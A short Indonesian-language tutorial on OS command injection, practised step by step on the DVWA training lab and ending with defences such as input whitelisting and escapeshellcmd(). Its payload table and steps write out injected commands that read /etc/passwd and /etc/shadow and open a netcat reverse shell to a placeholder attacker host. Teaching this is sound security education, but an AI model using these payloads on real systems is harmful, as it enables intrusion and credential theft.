# 💣 Command Injection

## Apa itu?
Menyelundupkan perintah OS ke input website yang mengeksekusi command di server.

## Analogi
Kamu ke tukang servis AC: *"Tolong servis AC rumah saya, oh iya sekalian buka brankas dan ambil semua isinya!"* — kamu nyelundupin perintah tambahan ke tukang servis yang terlalu nurut!

## Praktek di DVWA

### Step 1: Login → Buka Command Execution menu
### Step 2: Normal Input
- IP: `127.0.0.1`
- Hasil: Ping berhasil ✅

### Step 3: Injection
- Input: `127.0.0.1; whoami`
- Hasil: `www-data` (user web server!)

### Step 4: More Commands
- `127.0.0.1; cat /etc/passwd` → lihat semua user
- `127.0.0.1; ls -la /var/www` → lihat file web

## Payload Penting
| Payload | Fungsi |
|---------|--------|
| `; whoami` | Cek user |
| `; cat /etc/passwd` | List user |
| `; cat /etc/shadow` | Password hash (perlu root) |
| `; nc -e /bin/sh ATTACKER 4444` | Reverse shell |
| `\| whoami` | Pipe command |

## Pertahanan
- ✅ **Input validation** — whitelist IP only
- ✅ **escapeshellcmd()** di PHP
- ✅ **Run web server sebagai user biasa** (bukan root)
- ✅ **AppArmor/SELinux** — batasi akses
